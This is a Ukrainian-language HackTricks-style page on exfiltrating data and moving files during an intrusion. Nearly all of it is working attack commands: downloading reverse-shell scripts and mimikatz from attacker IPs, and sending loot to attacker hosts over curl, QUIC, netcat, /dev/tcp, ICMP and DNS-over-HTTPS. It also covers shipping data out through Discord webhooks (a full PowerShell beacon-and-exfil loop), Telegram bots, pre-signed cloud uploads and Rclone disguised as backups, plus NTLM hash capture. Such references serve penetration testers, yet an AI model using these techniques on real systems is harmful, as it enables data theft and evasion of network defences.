# <span class="translation-source-anchor" id="exfiltration"></span>Виведення даних

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Щоб побачити повний приклад розміщення викрадених даних у `C:\Users\Public` і їх виведення за допомогою Rclone під виглядом звичайного резервного копіювання, ознайомтеся з наведеним нижче робочим процесом.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Домени, які часто додають до списків дозволених для виведення інформації

Перегляньте [https://lots-project.com/](https://lots-project.com/), щоб знайти домени, які часто додають до списків дозволених і якими можна зловживати

## <span class="translation-source-anchor" id="copypaste-base64"></span>Копіювати\&Вставити Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Завантаження файлів

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer із виведенням GET і POST-запитів (а також заголовків)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Модуль Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPS-сервер**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Якщо правила контролю вихідного трафіку налаштовані для перевірки класичного **TCP/443** , але допускають **UDP/443**, примусове використання **HTTP/3** може перевести передавання на **QUIC** замість TLS через TCP. На стороні зловмисника потрібна вбудована підтримка HTTP/3 (наприклад, зворотний проксі або кінцева точка завантаження, що вже оголошує `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

У дослідницькій статті 2025 року (QUIC-Exfil) виявлено, що зашифровані заголовки QUIC і динамічна зміна адрес можуть ускладнити виявлення виведення даних на рівні брандмауера порівняно з каналами на основі TLS або DNS, а також продемонстровано метод із пріоритетною адресою сервера, який маскує виведення даних під міграцію з’єднання на стороні сервера.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Завантаження в об’єктне сховище за попередньо підписаними URL-адресами або делегованими дозволами

Якщо ви можете створити або отримати короткочасну **підписану URL-адресу**, жертві знадобиться лише звичайний HTTPS-клієнт. Це дає змогу не встановлювати на хост хмарні SDK або облікові дані з тривалим строком дії.<sup>[[8]](#references)</sup> Це також може зливатися зі звичайним трафіком об’єктного сховища.

**Linux / macOS (попередньо підписаний `PUT` для AWS S3)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (попередньо підписаний `PUT` для AWS S3)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS-адреса Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Попередньо підписані URL-адреси / токени SAS зазвичай обмежують **шлях**, **HTTP-метод** і **термін дії**.<sup>[[8]](#references)[[10]](#references)</sup>
- Для Azure Blob `Put Blob` параметр `x-ms-blob-type: BlockBlob` є обов’язковим.<sup>[[10]](#references)</sup>
- Цей підхід добре працює з `curl`, `Invoke-WebRequest` або будь-яким спеціальним імплантом, який може виконувати необроблений HTTPS-запит `PUT`.

### goshs

[goshs](https://github.com/patrickhener/goshs) — це заміна `python3 -m http.server` у вигляді одного бінарного файла.<sup>[[4]](#references)</sup>
Він підтримує завантаження й вивантаження файлів, WebDAV, SFTP, SMB, TLS, автентифікацію, посилання на спільний доступ і функції взаємодії поза основним каналом (DNS, SMTP, перехоплення хешів NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Вебхуки (Discord/Slack/Teams) для C2 і ексфільтрації даних

Вебхуки — це HTTPS-ендпоїнти лише для запису, які приймають JSON і необов’язкові частини файлів. Їх зазвичай дозволено для довірених доменів SaaS, і для них не потрібні ключі OAuth/API, що робить їх зручними для маякування й ексфільтрації з мінімальними перешкодами.<sup>[[5]](#references)[[6]](#references)</sup>

Основні ідеї:
- Ендпоїнт: Discord використовує https://discord.com/api/webhooks/<id>/<token>
- Надішліть POST-запит із типом multipart/form-data, що містить частину з назвою payload_json і значенням {"content":"..."}, а також необов’язкові частини файлів із назвою file.
- Шаблон циклу оператора: періодичний маяк -> розвідка каталогів -> цільова ексфільтрація файлів -> дамп розвідданих -> очікування. Відповідь HTTP 204 NoContent/200 OK підтверджує доставлення.

PoC на PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Подібні підходи застосовуються на інших платформах для спільної роботи (Slack/Teams) через їхні вхідні вебхуки; відповідно змініть URL-адресу та схему JSON.
- Інформацію про DFIR артефактів кешу Discord Desktop і відновлення вебхуків/API див. на пов’язаній сторінці нижче.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Завантаження файлів через Telegram Bot API

Підготовлені файли можна заархівувати й надіслати через HTTPS до чату Telegram за допомогою методу Bot API `sendDocument`. У наведеному випадку цей канал використовувався для ексфільтрації архіву.<sup>[[16]](#references)[[17]](#references)</sup>

Відправнику потрібні дійсний токен бота й чат призначення, куди бот може надсилати повідомлення. Укажіть чат у полі `chat_id`, а локальний архів — у полі `document` запиту multipart/form-data. Наразі розміщений API обмежує розмір документів до 50 МБ; перевірте поле JSON `ok`, щоб відрізнити успішне виконання від помилки API.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Артефакти реєстру як канал зворотного зв’язку

Якщо код уже виконується у робочому процесі збирання або документації та може автентифікуватися в реєстрі пакетів, сам реєстр може слугувати каналом зворотного зв’язку. У прикладах GemStuffer одне корисне навантаження створило **новий gem** із отриманими файлами відповіді й намагалося опублікувати його через RubyGems' `/api/v1/gems`; інше записало отриману відповідь у `README.md`, видалило свій завантажувач `.yardopts`, і спробувало опублікувати **нову версію того самого gem**. Це відрізняється від хука під час встановлення та потребує дійсних облікових даних для публікації й доступу до зовнішнього реєстру.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

У другому варіанті **конфігурацію вебхуків реєстру використовували як сховище**, а не як канал вихідного зворотного виклику. Відповідь стискали за допомогою zlib, кодували у Base64, безпечний для URL, видаляли заповнення й розбивали на нумеровані сегменти URL довжиною не більш як 220 символів. За наявності ключа з дозволом керувати вебхуками `POST /api/v1/web_hooks` приймає `gem_name` і `url`; `GET /api/v1/web_hooks.json` повертає список збережених URL для цього облікового запису. Нумеровані сегменти й маркер завершення дають уповноваженому читачеві змогу відновити дані. Хост `example.com` у прикладі був лише заповнювачем у збереженому значенні, а не свідченням наявності робочої кінцевої точки C2 чи успішної доставки.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Для початкового [шляху виконання YARD через `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds) канал реєстру є лише можливістю після виконання. Успішний `POST` або артефакт, який можна прочитати пізніше, потрібно спостерігати окремо; у наведених зразках переважно показано спроби публікації та реєстрації.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Значення реєстру Windows для підготовки даних і повернення результатів

За наявності виконання коду на хості Windows і дозволу на запис до ключа HKLM вміст файлів можна підготувати у значеннях `REG_SZ` замість окремих файлів. У описаному робочому процесі PowerShell вибирав до 40 файлів за розширенням і розміром, кодував їх у Base64 і зберігав шлях до кожного оригіналу та закодований вміст у нумерованому значенні в `HKLM:\SOFTWARE`. Також записувалося значення з кількістю. Це **локальна підготовка даних**, а не викрадення даних самим реєстром; у звіті описано окремі копії через SMB та завантаження HTTP.<sup>[[15]](#references)</sup>

У тому самому звіті описано окрему спробу використання резервних облікових даних через DCOM/CIM із застосуванням Remote Registry для повернення результатів із `HKLM\SOFTWARE\VC31`. Її результат невідомий. Наведений нижче скорочений приклад ілюструє підготовку фінансових файлів, а не той попередній шлях повернення результатів.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Назви значень довільні. У цьому шаблоні лічильник збільшується **до** перевірки розміру закодованих даних. Згідно зі звітом, скрипт також придушував помилки запису. Отже, `FINCOUNT` фіксує кількість файлів, які розглядалися, а не обов’язково кількість записаних значень; перевірте, які значення справді існують.<sup>[[15]](#references)</sup> Щоб скористатися іншим шляхом повернення результатів, див. [отримання виводу WMI за допомогою Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (викрадення даних у хмарне сховище або об’єктне сховище)

Сучасні зловмисники часто **готують викрадені дані локально** , а потім використовують [Rclone](https://rclone.org/), щоб передавання виглядало як звичайне резервне копіювання чи синхронізація. Практичний шаблон:

1. Звичайне віддалене сховище (`s3`, `webdav`, `drive`, `mega`, ...)
2. Обгортка `crypt`, щоб **шифрувати вміст і назви файлів на клієнтському боці**
3. Необов’язкова обгортка `chunker`, якщо постачальник установлює обмеження на розмір об’єктів або потрібні менші одиниці завантаження

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` може шифрувати і вміст файлів, і їхні назви.<sup>[[3]](#references)</sup>
- `chunker` непомітно розділяє великі файли на частини та збирає їх знову під час завантаження.<sup>[[11]](#references)</sup>
- `rclone.conf` зберігає секрети `crypt` в **обфускованому** вигляді, що не забезпечує надійного захисту даних у стані спокою.<sup>[[3]](#references)</sup> Для короткочасних операцій використовуйте окремий тимчасовий файл конфігурації та видаляйте його після завершення. Якщо потрібно зберігати його довше, надавайте перевагу зашифрованому керуванню конфігурацією (`RCLONE_CONFIG_PASS` / `--password-command`), а не залишайте незахищений `rclone.conf` на диску.<sup>[[11]](#references)</sup>
- Якщо цільова система вже синхронізує **OneDrive**, **Google Drive** або **Dropbox**, копіювання викрадених даних до синхронізованої директорії дає змогу скористатися вже схваленим клієнтом замість розміщення нового бінарного файла для передавання.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTP-сервер (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTP-сервер (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTP-сервер (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Клієнт **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali як сервер

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Або створіть спільний ресурс SMB **за допомогою samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) — це альтернатива у вигляді одного бінарного файла, яка надає доступ до файлів через SMB і перехоплює хеші NTLM клієнтів, що підключаються.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

На машині зловмисника має працювати SSHd.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Якщо на комп’ютері жертви є SSH, зловмисник може підключити директорію з комп’ютера жертви до свого.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Завантажити файл із комп’ютера жертви

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Завантажити файл на комп’ютер жертви

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

завдяки **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS через HTTPS (DoH)

Якщо звичайний DNS через UDP/53 створює помітний трафік або заблокований, але вихідні HTTPS-з’єднання загалом дозволені, типовий спосіб ексфільтрації через DNS-мітки можна вбудувати в запити **DoH** до загальнодоступного резолвера. Довжина кожної мітки має бути значно меншою за ліміт DNS у 63 байти; використовуйте алфавіт, безпечний для DNS, наприклад Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

На авторитетному DNS-сервері для `exf.attacker.tld` відсортуйте запити за числовим префіксом і відновіть потік Base32. Так трафік проходить через HTTPS до резолвера, а не через класичний DNS на UDP/53.<sup>[[2]](#references)</sup>

Щоб скористатися інструментами для повноцінного двостороннього DNS-тунелю (`iodine`, `dnscat2` тощо), перегляньте [сторінку про тунелювання](tunneling-and-port-forwarding.md).

## **SMTP**

Якщо ви можете надсилати дані на SMTP-сервер, за допомогою Python можна створити SMTP-сервер для їх отримання:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) може швидко запустити SMTP-сервер для перехоплення зворотних листів під час сценаріїв ексфільтрації OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Отримані листи та зворотні виклики відображаються безпосередньо у виводі термінала.
Можна поєднати із сервером DNS-зворотних викликів для повного покриття OOB:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

За замовчуванням у XP і 2003 (в інших версіях його потрібно явно додати під час інсталяції)

У Kali **запустіть сервер TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Сервер TFTP на Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

На **цільовій системі** підключіться до сервера Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Завантажте файл за допомогою однорядкового PHP-скрипту:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Жертва**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Програма `debug.exe` не лише дає змогу переглядати двійкові файли, а й має **можливість відновлювати їх із шістнадцяткового коду**. Це означає, що `debug.exe` може створити двійковий файл, якщо передати йому його шістнадцяткове представлення. Однак важливо враховувати, що debug.exe має **обмеження: він може збирати файли розміром до 64 КБ**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Потім скопіюйте текст і вставте його в оболонку Windows — буде створено файл nc.exe.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Передавання файлів до Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS — DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Бекенд `crypt` у Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord як C2 та залишені кешовані докази](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Вебхуки Discord — виконання вебхука](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Криміналістичний набір Discord (аналізатор кешу)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Завантаження об’єктів за допомогою попередньо підписаних URL-адрес — Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: використання функції Preferred Address сервера в QUIC для атак на викрадення даних](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) — сховище Azure](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Документація Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack — розслідування RubyGems і RubyDoc](https://www.rubyhack.ai/)
- [13] [Дослідження безпеки JFrog — аналіз GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API RubyGems.org — методи gem і вебхуків](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender — 3AM атакує європейські школи](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin — Gorbag: орки на кордоні (технічний звіт)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [Дослідження ESET — Gorbag: орки на кордоні збирають розвіддані в Україні](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [API ботів Telegram — sendDocument](https://core.telegram.org/bots/api#senddocument)
